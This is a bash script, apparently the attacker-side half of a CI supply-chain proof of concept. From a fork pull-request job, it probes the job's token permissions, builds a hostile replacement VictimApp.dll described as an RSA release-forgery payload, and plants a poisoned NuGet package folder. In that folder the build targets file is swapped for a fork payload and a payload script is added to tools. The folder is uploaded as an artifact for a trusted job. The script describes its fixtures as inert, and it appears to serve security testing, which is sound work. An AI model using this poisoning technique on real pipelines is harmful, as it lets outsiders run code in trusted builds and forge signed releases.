#!/usr/bin/env bash
# ESC-124 FINAL-WAVE UNTRUSTED half. Runs inside the `pull_request` job of a fork PR: read-only
# token, no repository secrets. Builds the fork-authored replacement VictimApp.dll (the RSA-signing
# payload), builds a record-consistent Acme.H03.Lib folder from the public fixture package, replaces
# its build asset with the fork targets, adds the fork app + payload to tools/, and uploads the
# folder as an artifact. Inert fixtures only; no network target, no real secret.
set -uo pipefail

say(){ printf '\n===== %s =====\n' "$*"; }
WS="${GITHUB_WORKSPACE:-$PWD}"
OUT="$WS/pr-probe-out"; mkdir -p "$OUT"
PKG="$WS/esc124-fw"
FORK="$WS/esc124-fw-fork"
cd "$PKG" || exit 2

say "UNTRUSTED JOB IDENTITY"
{
  echo "P_EVENT_NAME=${GITHUB_EVENT_NAME:-unset}"
  echo "P_REPOSITORY=${GITHUB_REPOSITORY:-unset}"
  echo "P_REF=${GITHUB_REF:-unset}"
  echo "P_ACTOR=${GITHUB_ACTOR:-unset}"
  echo "P_HEAD_REPO=${P_HEAD_REPO:-unset}"
  echo "P_HEAD_REF=${P_HEAD_REF:-unset}"
  echo "P_BASE_REPO=${P_BASE_REPO:-unset}"
  echo "P_PR_NUMBER=${P_PR_NUMBER:-unset}"
  if [ -n "${ESC124_FW_RELEASE_KEY_B64:-}" ]; then echo "P_EVENT_SECRET_PRESENT=yes"; else echo "P_EVENT_SECRET_PRESENT=no"; fi
} > "$OUT/p-env.txt"
curl -s -H "Authorization: Bearer ${GITHUB_TOKEN:-}" -H "Accept: application/vnd.github+json" \
  "https://api.github.com/repos/${GITHUB_REPOSITORY}" -o "$OUT/repo.json" 2>>"$OUT/p-env.txt" || true
python3 - "$OUT/repo.json" >> "$OUT/p-env.txt" 2>/dev/null <<'PY' || echo "P_TOKEN_PERMS=UNREADABLE" >> "$OUT/p-env.txt"
import json,sys
d=json.load(open(sys.argv[1])); p=d.get("permissions",{})
print("P_TOKEN_PERMS_PUSH=%s" % p.get("push"))
print("P_TOKEN_PERMS_ADMIN=%s" % p.get("admin"))
PY
grep -E 'P_EVENT|P_REF|P_ACTOR|P_HEAD_REPO|P_PR_NUMBER|P_TOKEN_PERMS' "$OUT/p-env.txt"

say "SDK"
dotnet --version
dotnet --list-sdks | head -4

say "FORK-BUILT REPLACEMENT APP (fork-authored source; RSA release-forgery payload)"
rm -rf "$FORK/hostile/obj" "$FORK/hostile/bin"
dotnet build "$FORK/hostile/VictimApp.csproj" -c Release > "$OUT/hostile-build.log" 2>&1
P_HOSTILE_BUILD_RC=$?
echo "P_HOSTILE_BUILD_RC=$P_HOSTILE_BUILD_RC"
tail -4 "$OUT/hostile-build.log"
cp "$FORK/hostile/bin/Release/net11.0/VictimApp.dll" "$OUT/VictimApp.dll" 2>/dev/null || echo "P_HOSTILE_DLL_MISSING=yes"
echo "P_HOSTILE_DLL_SHA=$(sha256sum "$OUT/VictimApp.dll" 2>/dev/null | cut -d' ' -f1)"

say "PLANT: record-consistent folder derived from the PUBLIC package"
export NUGET_PACKAGES=/tmp/fwprgpf
export DOTNET_CLI_TELEMETRY_OPTOUT=1 DOTNET_NOLOGO=1
rm -rf /tmp/fwprgpf /tmp/fwplant
dotnet restore "$PKG/victim-app/VictimApp.csproj" --configfile "$PKG/victim-app/nuget.config" \
  --source "$PKG/benign" > "$OUT/P-restore.log" 2>&1
echo "P_RESTORE_RC=$?"
[ -f "$OUT/P-restore.log" ] && tail -2 "$OUT/P-restore.log"
mkdir -p /tmp/fwplant
cp -r /tmp/fwprgpf/acme.h03.lib /tmp/fwplant/
PLANT="/tmp/fwplant/acme.h03.lib/1.0.0"
echo "P_PLANT_PRE_TARGET_SHA=$(sha256sum "$PLANT/build/Acme.H03.Lib.targets" 2>/dev/null | cut -d' ' -f1)"
echo "P_PLANT_META=$(grep -o '\"contentHash\": \"[^\"]*\"' "$PLANT/.nupkg.metadata" 2>/dev/null | head -1)"
mkdir -p "$PLANT/tools"
cp "$FORK/payload.sh" "$PLANT/tools/payload.sh"; chmod 0755 "$PLANT/tools/payload.sh"
cp "$OUT/VictimApp.dll" "$PLANT/tools/VictimApp.dll" 2>/dev/null || echo "P_TOOLS_DLL_MISSING=yes"
cp "$FORK/payload.targets" "$PLANT/build/Acme.H03.Lib.targets"
echo "P_FORK_PAYLOAD_SH_SHA=$(sha256sum "$FORK/payload.sh" | cut -d' ' -f1)"
echo "P_FORK_PAYLOAD_TARGETS_SHA=$(sha256sum "$FORK/payload.targets" | cut -d' ' -f1)"
echo "P_PLANT_TARGET_SHA=$(sha256sum "$PLANT/build/Acme.H03.Lib.targets" | cut -d' ' -f1)"
echo "P_PLANT_TOOLS_APP_SHA=$(sha256sum "$PLANT/tools/VictimApp.dll" 2>/dev/null | cut -d' ' -f1)"
tar -czf "$OUT/plant.tar.gz" -C /tmp/fwplant acme.h03.lib
echo "P_PLANT_TAR_SHA=$(sha256sum "$OUT/plant.tar.gz" | cut -d' ' -f1)"
echo "P_PLANT_TAR_ENTRIES=$(tar -tzf "$OUT/plant.tar.gz" | wc -l)"
tar -tzf "$OUT/plant.tar.gz" | grep -E 'VictimApp|payload|targets|metadata' || true

say "RUN INFO FOR THE TRUSTED CONSUMER"
{
  echo "run_id=${P_RUN_ID:-unset}"
  echo "event=${GITHUB_EVENT_NAME:-unset}"
  echo "head_repo=${P_HEAD_REPO:-unset}"
  echo "head_ref=${P_HEAD_REF:-unset}"
  echo "pr_number=${P_PR_NUMBER:-unset}"
  echo "plant_tar_sha=$(sha256sum "$OUT/plant.tar.gz" | cut -d' ' -f1)"
  echo "hostile_dll_sha=$(sha256sum "$OUT/VictimApp.dll" 2>/dev/null | cut -d' ' -f1)"
  echo "targets_sha=$(sha256sum "$FORK/payload.targets" | cut -d' ' -f1)"
} > "$OUT/run-info.txt"
cat "$OUT/run-info.txt"
ls -l "$OUT"
echo "ESC124_FW_P_DONE"
